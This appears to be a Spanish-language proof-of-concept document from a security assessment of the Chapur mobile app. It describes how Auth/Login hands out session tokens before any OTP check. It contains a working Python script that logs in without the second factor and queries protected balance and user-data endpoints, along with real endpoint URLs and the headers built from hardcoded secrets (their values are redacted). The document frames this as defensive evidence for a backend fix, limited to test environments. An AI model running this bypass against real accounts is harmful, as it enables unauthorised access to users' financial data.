# Réplica del login sin OTP — Chapur 6.6.58

> **Nota:** los valores de secretos encontrados en el APK se redactaron en esta copia del repositorio para no dejarlos permanentemente en el historial de git. Los valores reales se entregaron directamente al usuario fuera de git; también pueden recuperarse releyendo el APK en los archivos y líneas que se citan junto a cada placeholder `[REDACTADO — ...]`.

Este documento describe cómo armar un **script independiente** (sin tocar el APK ni el teléfono) que repita exactamente lo que hace la app en el login, para comprobar el hallazgo 1 de `SECURITY_REPORT.md`: que `Auth/Login` entrega un token de sesión usable **antes** de que exista cualquier validación de OTP, y que ese token sirve para llamar a los demás endpoints protegidos.

Es la forma más limpia de probar el hallazgo, porque no depende de parchar la app (ver el problema que tuvo ese enfoque en versiones anteriores de `POC_PARCHE_APKTOOL_OTP.md`): aquí se reproduce la llamada HTTP tal cual, fuera de la app, con todo lo que el cliente necesita según el código.

**Uso exclusivo:** ambiente de pruebas propio (QA/DEV), con una cuenta de prueba creada para esto. No usar contra producción ni cuentas reales. El objetivo es generar evidencia para que backend corrija el diseño, documentada en `SECURITY_REPORT.md`.

---

## 1. Lo que hace falta y de dónde sale

### 1.1. URL base según ambiente

La app elige la URL base según `GlobalKeys.Companion.getEnvironmentMode()`. Hay **tres familias de URL** (no una sola), según qué endpoint se llame:

| Familia | Función Kotlin | Producción (`PRODUCTION_PRIMARY`) | DEV | QA (legado, HTTP) |
|---|---|---|---|---|
| Servicios "nuevos" (`Auth/Login`, `Wallet/App/*`, `v1/tramite-digital/*`) | `getNewServiceUrl()` | `https://chapur63.chapur.com/ServicePrimeBootV2/WS/Servicio/Rest/` | `https://chapur63.chapur.com/WS_WALLET_DEV_V2/WS/Servicio/Rest/` | `https://chapur63.chapur.com/WS_WALLET_QA_V2/WS/Servicio/Rest/` |
| Servicios "clásicos" primarios (`GeneralParams/*`, `Dta_WS_*`) | `getBaseUrlServicePrimary()` | `https://chapur63.chapur.com/ServicioAPP.PCCRE_V3/` | `https://chapur63.chapur.com/WSRF.PCCRE_DEV_V2/` | `https://chapur63.chapur.com/WSRF.PCCRE_QA_V2/` |
| Servicios "clásicos" secundarios | `getBaseUrlServiceSecondary()` | `https://chapur63.chapur.com/ServicioAPP.PCCRE_V3_EDTCA/` | igual que arriba | igual que arriba |

**Para el login y el bypass de OTP, la familia relevante es la primera** (`getNewServiceUrl()`), porque `Auth/Login` se llama ahí (confirmado en `domain/repositories/AuthRepositoryImpl.authenticate()`, que construye un `ApiRequest(url = "Auth/Login", method = POST, body = LoginRequest(...))` y lo ejecuta con `ApiClientImp`, no con el Retrofit clásico).

Para pruebas, usar el ambiente de **QA o DEV**, nunca `PRODUCTION_PRIMARY`.

### 1.2. Cuerpo de la petición `Auth/Login`

`data/remote/models/request/auth/LoginRequest.java`:
```json
{
  "username": "<usuario de prueba>",
  "password": "<contraseña de prueba>",
  "sVersionApp": "6.6.58",
  "stypeApp": "<valor que use la app — confirmar con una captura real, ver sección 3>"
}
```
Método: `POST`
URL completa: `<getNewServiceUrl()> + "Auth/Login"`

### 1.3. Respuesta esperada

`data/remote/models/response/auth/LoginResponse.java` — campos relevantes:
```json
{
  "status": 1,
  "result": "...",
  "id": 0,
  "tokenSpring": "<JWT o token de los servicios nuevos>",
  "refreshTokenSpring": "<token de refresco>",
  "sToken": "<token de los servicios clásicos>",
  "sTokenExpire": "...",
  "sError": "",
  "data": {
      "numiden": 123456,
      "email": "...",
      "phone": "...",
      "cardNumber": "...",
      "deviceId": "...",
      "sessionType": 0,
      "...": "resto de UserResponse"
  }
}
```

**Punto clave del hallazgo 1:** `tokenSpring` y `sToken` llegan en esta misma respuesta, **sin que se haya llamado todavía a ningún endpoint de OTP** (`Seguridad/CDobleAutentificacionEmail/Sms`, `CValidaDobleAutentificacionEmail/Sms`). Si esos tokens funcionan contra endpoints protegidos (sección 4), el hallazgo queda confirmado.

### 1.4. Encabezados necesarios para los endpoints "nuevos" (los que usan el token recién obtenido)

`core/network/client/ApiClientImp.java`:
```
Authorization: Bearer <tokenSpring>
```
(`AUTH_HEADER_NAME = "Authorization"`, prefijo `"Bearer"` confirmado en `AuthorizationTokenManagerImp.TOKEN_TYPE`).

### 1.5. Encabezados necesarios para los endpoints "clásicos" (`GeneralParams/*`, `Dta_WS_*`, etc.)

`core/drivers/api/interceptors/ChapurApiInterceptor.java` — agrega a **toda** petición clásica:
```
Authorization: Bearer <sToken>      # o, si no hay sesión: Bearer [REDACTADO — ver DEFAULT_TOKEN en ChapurApiInterceptor.java]
X-Device-Id: <ANDROID_ID o deviceId guardado>
X-Secret-Key: <ver tabla abajo>
X-Real-IP-Device: <IP local del dispositivo — no parece validarse estrictamente>
```

**Secretos hardcodeados encontrados (hallazgo 8 de `SECURITY_REPORT.md`) — útiles para esta réplica:**

| Secreto | Valor | De dónde sale |
|---|---|---|
| `DEFAULT_TOKEN` (fallback sin sesión) | `[REDACTADO — ver DEFAULT_TOKEN en ChapurApiInterceptor.java]` | `ChapurApiInterceptor.DEFAULT_TOKEN` |
| `X-Secret-Key` producción | `[REDACTADO — ver getSecretKey(), caso produccion, en GlobalKeysExtensionKt.java]` | `GlobalKeysExtensionKt.getSecretKey()`, case producción |
| `X-Secret-Key` DEV/QA/preprod | `[REDACTADO — ver getSecretKey(), resto de ambientes, en GlobalKeysExtensionKt.java]` | mismo método, resto de casos |

Son valores **fijos en el binario**, iguales para todas las instalaciones de la app — no hay que calcularlos ni derivarlos.

---

## 2. Script de réplica (Python)

```python
#!/usr/bin/env python3
"""
Replica del login de Chapur SIN pasar por OTP, para confirmar el hallazgo 1
de SECURITY_REPORT.md. SOLO contra QA/DEV, con cuenta de prueba.
"""
import requests

# --- Configurar para el ambiente de pruebas ---
AMBIENTE = "QA"  # o "DEV" — nunca "PRODUCTION"

BASE_URLS_NUEVOS = {
    "QA":  "https://chapur63.chapur.com/WS_WALLET_QA_V2/WS/Servicio/Rest/",
    "DEV": "https://chapur63.chapur.com/WS_WALLET_DEV_V2/WS/Servicio/Rest/",
}
BASE_URLS_CLASICOS = {
    "QA":  "https://chapur63.chapur.com/WSRF.PCCRE_QA_V2/",
    "DEV": "https://chapur63.chapur.com/WSRF.PCCRE_DEV_V2/",
}
X_SECRET_KEY = "[REDACTADO — ver getSecretKey(), resto de ambientes, en GlobalKeysExtensionKt.java]"  # no-producción
DEFAULT_TOKEN = "[REDACTADO — ver DEFAULT_TOKEN en ChapurApiInterceptor.java]"

USERNAME = "usuario_de_prueba"
PASSWORD = "contraseña_de_prueba"

session = requests.Session()
base_nuevo = BASE_URLS_NUEVOS[AMBIENTE]
base_clasico = BASE_URLS_CLASICOS[AMBIENTE]

# ---------------------------------------------------------------------------
# 1) Login — SIN pasar nunca por Seguridad/CDobleAutentificacionEmail/Sms
# ---------------------------------------------------------------------------
login_body = {
    "username": USERNAME,
    "password": PASSWORD,
    "sVersionApp": "6.6.58",
    "stypeApp": "2",   # <-- CONFIRMAR este valor con una captura real (ver sección 3)
}

r = session.post(base_nuevo + "Auth/Login", json=login_body, timeout=15)
print("Auth/Login ->", r.status_code)
login_resp = r.json()
print(login_resp)

token_spring = login_resp.get("tokenSpring", "")
s_token = login_resp.get("sToken", "")
user_data = login_resp.get("data", {})

if not token_spring and not s_token:
    raise SystemExit("El login no devolvió ningún token — revisar credenciales/ambiente antes de seguir.")

print("\n[*] Tokens obtenidos SIN pasar por OTP:")
print("    tokenSpring:", token_spring[:40], "...")
print("    sToken     :", s_token[:40], "...")

# ---------------------------------------------------------------------------
# 2) Probar un endpoint "nuevo" protegido con tokenSpring
# ---------------------------------------------------------------------------
headers_nuevo = {"Authorization": f"Bearer {token_spring}"}

numiden = user_data.get("numiden")
r2 = session.get(
    base_nuevo + f"Wallet/App/GetBalanceF2",
    headers=headers_nuevo,
    timeout=15,
)
print("\nWallet/App/GetBalanceF2 ->", r2.status_code)
print(r2.text[:500])

# ---------------------------------------------------------------------------
# 3) Probar un endpoint "clasico" protegido con sToken + X-Secret-Key
# ---------------------------------------------------------------------------
headers_clasico = {
    "Authorization": f"Bearer {s_token or DEFAULT_TOKEN}",
    "X-Secret-Key": X_SECRET_KEY,
    "X-Device-Id": user_data.get("deviceId", ""),
}
r3 = session.get(
    base_clasico + f"Account/GetUserData/{numiden}",
    headers=headers_clasico,
    timeout=15,
)
print("\nAccount/GetUserData/{numiden} ->", r3.status_code)
print(r3.text[:500])

print(
    "\n[*] Revisa con un proxy (Burp/mitmproxy) que en TODO este script jamás se"
    " llamó a Seguridad/CDobleAutentificacionEmail, CDobleAutentificacionSms,"
    " CValidaDobleAutentificacionEmail ni CValidaDobleAutentificacionSms."
    " Si los pasos 2 y 3 devolvieron datos reales (200 + contenido), el"
    " hallazgo 1 queda confirmado: el servidor no exige el OTP para aceptar"
    " el token."
)
```

### Qué ajustar antes de correrlo
- `USERNAME`/`PASSWORD`: cuenta de prueba en QA/DEV, con 2FA activo y, si se puede, "dispositivo nuevo" para esa cuenta (para que normalmente la app sí pidiera OTP).
- `stypeApp`: no se pudo confirmar el valor exacto por decompilación estática (ver limitaciones); capturar una petición real (sección 3) para llenarlo.
- Las rutas de los pasos 2 y 3 son ejemplos; cualquier endpoint de la tabla de `SECURITY_REPORT.md` sirve para la prueba.

---

## 3. Qué no se pudo confirmar solo con ingeniería inversa estática — cómo completarlo

El análisis del código da la estructura de la petición y los secretos fijos, pero **no puede confirmar con certeza total**:
- El valor exacto de `stypeApp` (parece ser un código numérico tipo de app — Android vs iOS, o build flavor — pero el valor concreto no quedó visible en la reconstrucción).
- Si hay encabezados adicionales inyectados por otro interceptor no revisado (versión de OS, locale, etc.) que el backend pudiera exigir.
- El Content-Type exacto y si el backend es estricto con él (`application/json` es el valor por defecto de la librería HTTP que usa la app, pero no se confirmó explícitamente en el código).

**La forma correcta de llenar estos huecos** es capturar **una sola** petición real de la app oficial (sin modificarla) contra el ambiente de QA, con un proxy de intercepción (Burp Suite / mitmproxy) instalando su certificado en el dispositivo/emulador de pruebas:

1. Instalar la app oficial (sin parchar) en un emulador/dispositivo de pruebas.
2. Configurar el proxy y su certificado como confiable en el dispositivo.
3. Hacer login una vez con la cuenta de prueba.
4. Copiar del proxy, tal cual, el request completo a `Auth/Login` (todos los headers y el body exacto).
5. Usar esos valores exactos en el script de la sección 2, en vez de los valores de ejemplo.

Esto no modifica la app ni requiere parchar nada — es observación pasiva de tráfico propio, en un ambiente propio.

---

## 4. Qué registrar como evidencia

1. El JSON exacto de la respuesta de `Auth/Login` (con los tokens, recortando los valores sensibles si el reporte se va a compartir ampliamente).
2. Las respuestas de al menos dos endpoints protegidos distintos (uno de la familia "nueva", uno de la "clásica"), mostrando que devuelven datos reales.
3. Captura del proxy confirmando que, durante toda la secuencia, no hubo ninguna llamada a los endpoints de OTP.
4. Ambiente usado (QA/DEV) y cuenta de prueba (nunca una cuenta real).

## 5. Conclusión

Si el script de la sección 2 corre contra QA/DEV y los pasos 2 y 3 devuelven datos reales de la cuenta sin que en ningún momento se haya llamado a `Seguridad/CDobleAutentificacionEmail/Sms` o `CValidaDobleAutentificacionEmail/Sms`, el hallazgo 1 de `SECURITY_REPORT.md` queda confirmado de la forma más directa posible: el segundo factor de autenticación no protege nada hoy, porque el servidor entrega credenciales completas desde el primer paso (usuario + contraseña), y el secreto de API fijo (hallazgo 8) hace que ni siquiera haga falta instalar la app original para construir la petición.

La corrección, como ya se documentó, está en el backend: `Auth/Login` no debería entregar `tokenSpring`/`sToken` utilizables hasta que el OTP correspondiente se valide cuando el dispositivo/usuario lo requiera.
